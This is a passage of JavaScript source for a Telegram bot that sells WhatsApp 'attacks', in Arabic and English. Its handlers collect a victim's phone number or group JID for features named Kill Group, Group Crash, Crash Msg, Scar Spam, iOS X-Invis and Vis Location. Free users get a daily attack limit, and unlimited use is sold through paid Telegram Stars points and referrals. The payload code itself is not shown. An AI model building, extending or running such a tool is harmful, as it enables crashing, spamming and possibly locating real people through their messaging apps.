                    ? `<blockquote>⚠️ <b>Personal Number Required</b>\n\nYou must link your personal WhatsApp number first.</blockquote>`
                    : `<blockquote>⚠️ <b>لازم تربط رقمك الشخصي</b>\n\nيجب ربط رقم واتساب الشخصي أولاً.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }
            setState(userId, 'enter_betagc_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Beta Group</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>${CE.people} <b>جروب بيتا</b>\n\nأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_killgroup', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            const chatId = ctx.chat.id.toString();
            const hasPersonal = (waSessions[chatId] && waSessions[chatId].length > 0);
            if (!hasPersonal) {
                const kb = { inline_keyboard: [[
                    { text: lang === 'en' ? 'Pair Now' : 'اربط الآن', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]]};
                const msg = lang === 'en'
                    ? `<blockquote>⚠️ <b>Personal Number Required</b>\n\nYou must link your personal WhatsApp number first.</blockquote>`
                    : `<blockquote>⚠️ <b>لازم تربط رقمك الشخصي</b>\n\nيجب ربط رقم واتساب الشخصي أولاً.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }
            setState(userId, 'enter_killgroup_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Kill Group</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>${CE.people} <b>كيل جروب</b>\n\نأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xgroupxxx', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            const chatId = ctx.chat.id.toString();
            const hasPersonal = (waSessions[chatId] && waSessions[chatId].length > 0);
            if (!hasPersonal) {
                const kb = { inline_keyboard: [[
                    { text: lang === 'en' ? 'Pair Now' : 'اربط الآن', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]]};
                const msg = lang === 'en'
                    ? `<blockquote>⚠️ <b>Personal Number Required</b>\n\nYou must link your personal WhatsApp number first.</blockquote>`
                    : `<blockquote>⚠️ <b>لازم تربط رقمك الشخصي</b>\n\nيجب ربط رقم واتساب الشخصي أولاً.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }
            setState(userId, 'enter_xgroupxxx_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Group Crash</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>${CE.people} <b>Group Crash</b>\n\nأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery('do_scarspam', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_scarspam_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Scar Spam</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Scar Spam</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_zanydelay', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_zanydelay_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Zany Delay</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Zany Delay</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_visloc', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_visloc_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Vis Location</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Vis Location</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_iosctt', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_iosctt_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Contact</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Contact</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xiosinv', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xiosinv_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS X-Invis</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS X-Invis</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_crashmsg', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crashmsg_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Crash Msg</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Crash Msg</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_sayrepeat', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_sayrepeat_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Say Repeat</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Say Repeat</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_betadelay', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_betadelay_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Beta Delay</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Beta Delay</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_groupinvis', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_groupinvis_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Group Invisible</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>${CE.people} <b>Group Invisible</b>\n\nأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

NOR.callbackQuery('wa_menu', async (ctx) => { /* redirect to pair_menu */
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const chatId = ctx.chat.id.toString();
            const personalCount = (waSessions[chatId] || []).length;

            const kb = { inline_keyboard: [
                [
                    { text: lang === 'en' ? 'Pair New Number' : 'ربط رقم جديد', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: '5388704211397522006' },
                    { text: lang === 'en' ? 'My Numbers' : 'أرقامي', callback_data: 'wa_my_numbers', style: 'primary', icon_custom_emoji_id: '5298853345241358103' }
                ],
                [
                    { text: lang === 'en' ? 'Delete Number' : 'حذف رقم', callback_data: 'wa_delete_number', style: 'danger', icon_custom_emoji_id: '5215376811847858237' },
                    { text: '🔙', callback_data: 'pair_menu', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]
            ]};

            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>WhatsApp Management</b>\n\nYour connected numbers: <b>${personalCount}</b>\n\n${CE.satellite} Pair New Number — Connect a new WhatsApp number\n${CE.folder} My Numbers — View your connected numbers\n${CE.tools} Delete Number — Remove a connected number\n\n💡 You can connect multiple numbers.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.satellite} <b>إدارة واتساب</b>\n\nأرقامك المتصلة: <b>${personalCount}</b>\n\n${CE.satellite} ربط رقم جديد — اربط رقم واتساب جديد\n${CE.folder} أرقامي — عرض أرقامك المتصلة\n${CE.tools} حذف رقم — إزالة رقم متصل\n\n💡 يمكنك ربط أكثر من رقم.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery('wa_pair_new', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            setState(userId, 'enter_reqpair');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>📱 <b>Pair WhatsApp Number</b>\n\nSend the phone number with country code.\nExample: <code>+92020065715</code>\n\n💡 You can pair multiple numbers — each one adds to your session pool.</blockquote>`
                : `<blockquote>📱 <b>ربط رقم واتساب</b>\n\nأرسل رقم الهاتف مع رمز الدولة.\nمثال: <code>+92020065715</code>\n\n💡 يمكنك ربط أكثر من رقم — كل رقم يضاف لمجموعتك.</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery('wa_my_numbers', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const chatId = ctx.chat.id.toString();

            const authPath = `./Love/auth/${chatId}`;
            let numbers = [];
            if (fs.existsSync(authPath)) {
                try {
                    numbers = fs.readdirSync(authPath).filter(n => fs.existsSync(path.join(authPath, n, 'creds.json')));
                } catch {}
            }
            const connectedNums = (waSessions[chatId] || []).map(s => s.num);

            const keyboard = createBackKeyboard('pair_menu', lang);

            let msg;
            if (numbers.length === 0) {
                msg = lang === 'en'
                    ? `<blockquote>${CE.folder} <b>Your Numbers</b>\n\n❌ No numbers connected.\n\nUse "${CE.satellite} Pair New Number" to connect.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                    : `<blockquote>📋 <b>أرقامي</b>\n\n❌ لا توجد أرقام متصلة.\n\nاستخدم "➕ ربط رقم جديد" للربط.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            } else {
                const list = numbers.map((n, i) => {
                    const isConnected = connectedNums.includes(n);
                    return `${i + 1}. <code>+${n}</code> ${isConnected ? '🟢 متصل' : '🔴 غير متصل'}`;
                }).join('\n');
                msg = lang === 'en'
                    ? `<blockquote>📋 <b>Your Numbers (${numbers.length})</b>\n\n${list}</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                    : `<blockquote>📋 <b>أرقامك (${numbers.length})</b>\n\n${list}</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            }
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('wa_delete_number', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const chatId = ctx.chat.id.toString();

            const authPath = `./Love/auth/${chatId}`;
            let numbers = [];
            if (fs.existsSync(authPath)) {
                try {
                    numbers = fs.readdirSync(authPath).filter(n => fs.existsSync(path.join(authPath, n, 'creds.json')));
                } catch {}
            }

            if (numbers.length === 0) {
                const keyboard = createBackKeyboard('pair_menu', lang);
                const msg = lang === 'en'
                    ? `<blockquote>❌ No numbers to delete.</blockquote>`
                    : `<blockquote>❌ لا توجد أرقام للحذف.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: keyboard });
                return;
            }

            const rows = numbers.map((n, i) => [{ text: `+${n}`, callback_data: `del_num_${i}`, style: i % 2 === 0 ? 'danger' : 'primary', icon_custom_emoji_id: '5215376811847858237' }]);
            rows.push([{ text: '🔙', callback_data: 'pair_menu', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }]);
            const kb = { inline_keyboard: rows };

            const msg = lang === 'en'
                ? `<blockquote>${CE.tools} <b>Delete Number</b>\n\nSelect the number to remove:</blockquote>`
                : `<blockquote>${CE.tools} <b>حذف رقم</b>\n\nاختر الرقم الذي تريد حذفه:</blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        NOR.callbackQuery(/^del_num_(\d+)$/, async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const chatId = ctx.chat.id.toString();
            const idx = parseInt(ctx.match[1]);

            const authPath = `./Love/auth/${chatId}`;
            let numbers = [];
            if (fs.existsSync(authPath)) {
                try {
                    numbers = fs.readdirSync(authPath).filter(n => fs.existsSync(path.join(authPath, n, 'creds.json')));
                } catch {}
            }

            if (idx >= numbers.length) {
                await ctx.reply('❌ Invalid selection');
                return;
            }

            const numToDelete = numbers[idx];
            const delPath = `./Love/auth/${chatId}/${numToDelete}`;

            if (waSessions[chatId]) {
                waSessions[chatId] = waSessions[chatId].filter(s => s.num !== numToDelete);
            }

            try {
                fs.rmSync(delPath, { recursive: true, force: true });
                const keyboard = createBackKeyboard('wa_menu', lang);
                const msg = lang === 'en'
                    ? `<blockquote>✅ Number <code>+${numToDelete}</code> deleted successfully.</blockquote>`
                    : `<blockquote>✅ تم حذف الرقم <code>+${numToDelete}</code> بنجاح.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: keyboard });
            } catch (err) {
                const keyboard = createBackKeyboard('wa_menu', lang);
                const msg = `<blockquote>❌ Failed to delete: ${err.message}</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: keyboard });
            }
        });


        
        NOR.callbackQuery('balance', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const isPremium = db.premium.includes(userId.toString()) || db.resellers.includes(userId.toString()) || isAdmin(userId);
            const lang = db.lang[userId] || 'ar';
            const points = getUserPoints(userId);
            const keyboard = createBackKeyboard('back_main', lang);
            const pointsDisplay = isPremium ? (lang === 'en' ? 'Unlimited ♾️' : 'غير محدود ♾️') : points;
            const dailyCheck = canUserAttack(userId);
            const dailyDisplay = isPremium
                ? (lang === 'en' ? 'Unlimited ♾️' : 'بلا حدود ♾️')
                : (lang === 'en' ? `${dailyCheck.remaining}/${dailyCheck.limit} left today` : `${dailyCheck.remaining}/${dailyCheck.limit} متبقي اليوم`);

            const msg = lang === 'en'
                ? `<blockquote>${CE.diamond} <b>Your Balance</b>\n\n📊 Status: ${isPremium ? '🟢 Premium' : '🔴 Free'}\n⭐ Points: <b>${pointsDisplay}</b>\n🔥 Attacks: <b>${dailyDisplay}</b></blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>${CE.diamond} <b>رصيدك الحالي</b>\n\n📊 الحالة: ${isPremium ? '🟢 مميز' : '🔴 عادي'}\n⭐ النقاط: <b>${pointsDisplay}</b>\n🔥 الهجمات: <b>${dailyDisplay}</b></blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('invite', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const botInfo = await ctx.api.getMe();
            const keyboard = createBackKeyboard('back_main', lang);

            const msg = lang === 'en'
                ? `<blockquote>🔗 <b>Your Invite Link</b>\n\n<code>https://t.me/${botInfo.username}?start=ref_${userId}</code>\n\n🎁 You get ${getInviteReward()} points for each new user.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>🔗 <b>رابط الدعوة الخاص بك</b>\n\n<code>https://t.me/${botInfo.username}?start=ref_${userId}</code>\n\n🎁 كل مستخدم جديد يسجل عن طريقك تحصل على ${getInviteReward()} نقاط.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        NOR.callbackQuery('recharge', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const keyboard = createRechargeKeyboard(lang);

            const msg = lang === 'en'
                ? `<blockquote>${CE.sparkles} <b>Recharge with Telegram Stars</b>\n\n⭐ 10 Stars = 50 Points\n⭐ 25 Stars = 150 Points\n⭐ 50 Stars = 350 Points\n⭐ 100 Stars = 800 Points\n\nChoose an amount.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                : `<blockquote>⭐ <b>شحن النقاط بالنجوم</b>\n\n⭐ 10 نجوم = 50 نقطة\n⭐ 25 نجوم = 150 نقطة\n⭐ 50 نجوم = 350 نقطة\n⭐ 100 نجوم = 800 نقطة\n\nاختر المبلغ المناسب.</blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
            await editOrReply(ctx, msg, { reply_markup: keyboard });
        });

        
        async function sendRechargeInvoice(ctx, starAmount, points, lang) {
            const title = lang === 'en' ? `${starAmount} Stars → ${points} Points` : `${starAmount} نجمة → ${points} نقطة`;
            const desc = lang === 'en' ? `Recharge ${points} points to your account` : `شحن ${points} نقطة إلى حسابك`;
            try {
                await ctx.api.sendInvoice(ctx.chat.id, {
                    title: title, description: desc, payload: `recharge_${points}`,
                    currency: 'XTR', prices: [{ amount: starAmount, label: `${starAmount} Stars` }]
                });
            } catch (err) {
                log('error', 'invoice', `Failed to send invoice: ${err.message}`);
                await ctx.reply(
                    lang === 'en' ? `❌ Failed: ${err.message}\n\n👨‍💻 ${DEVELOPER.full}` : `❌ فشل: ${err.message}\n\n👨‍💻 ${DEVELOPER.full}`,
                    { parse_mode: 'HTML' }
                );
            }
        }

        NOR.callbackQuery('recharge_10', async (ctx) => { await ctx.answerCallbackQuery(); await sendRechargeInvoice(ctx, 10, 50, getDB().lang[ctx.from.id] || 'ar'); });
        NOR.callbackQuery('recharge_25', async (ctx) => { await ctx.answerCallbackQuery(); await sendRechargeInvoice(ctx, 25, 150, getDB().lang[ctx.from.id] || 'ar'); });
        NOR.callbackQuery('recharge_50', async (ctx) => { await ctx.answerCallbackQuery(); await sendRechargeInvoice(ctx, 50, 350, getDB().lang[ctx.from.id] || 'ar'); });
        NOR.callbackQuery('recharge_100', async (ctx) => { await ctx.answerCallbackQuery(); await sendRechargeInvoice(ctx, 100, 800, getDB().lang[ctx.from.id] || 'ar'); });

        NOR.on('pre_checkout_query', async (ctx) => { await ctx.answerPreCheckoutQuery(true); });

        NOR.on('message:successful_payment', async (ctx) => {
            const userId = ctx.from.id.toString();
            const payload = ctx.message.successful_payment.invoice_payload;
            const match = payload && payload.match(/^recharge_(\d+)$/);
            if (match) {
                const pts = parseInt(match[1]);
                addUserPoints(userId, pts);
                const db = getDB();
                const lang = db.lang[userId] || 'ar';
                const newBalance = getUserPoints(userId);
                const msg = lang === 'en'
                    ? `<blockquote>✅ <b>Payment Successful! 🎉</b>\n\n⭐ You received <b>${pts}</b> points.\n💰 New balance: <b>${newBalance === Infinity ? 'Unlimited ♾️' : newBalance}</b></blockquote>\n\n👨‍💻 ${DEVELOPER.full}`
                    : `<blockquote>✅ <b>تم الدفع بنجاح! 🎉</b>\n\n⭐ حصلت على <b>${pts}</b> نقطة.\n💰 رصيدك الجديد: <b>${newBalance === Infinity ? 'غير محدود ♾️' : newBalance}</b></blockquote>\n\n👨‍💻 ${DEVELOPER.full}`;
                await ctx.reply(msg, { parse_mode: 'HTML' });
            }
        });

        
        NOR.callbackQuery('info', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const name = ctx.from.username ? `@${ctx.from.username}` : ctx.from.first_name;
            const uptime = getRuntime();
            const status = GetNORLove(userId);
            const keyboard = createBackKeyboard('back_main', lang);

            const msg = lang === 'en'
                ? `<blockquote>${CE.search} <b>Bot Information</b>\n\n🤖 Bot: <b>${config.bot}</b>\n👤 Name: ${name}\n📊 Status: ${status}\n⏱️ Uptime: ${uptime}\n` +
                `🔥 Daily Limit: ${dailyLimit}\n` +
                `🎁 Invite Reward: ${inviteReward}\n` +
                `📊 Today Attackers: ${todayAttacks}\n` +
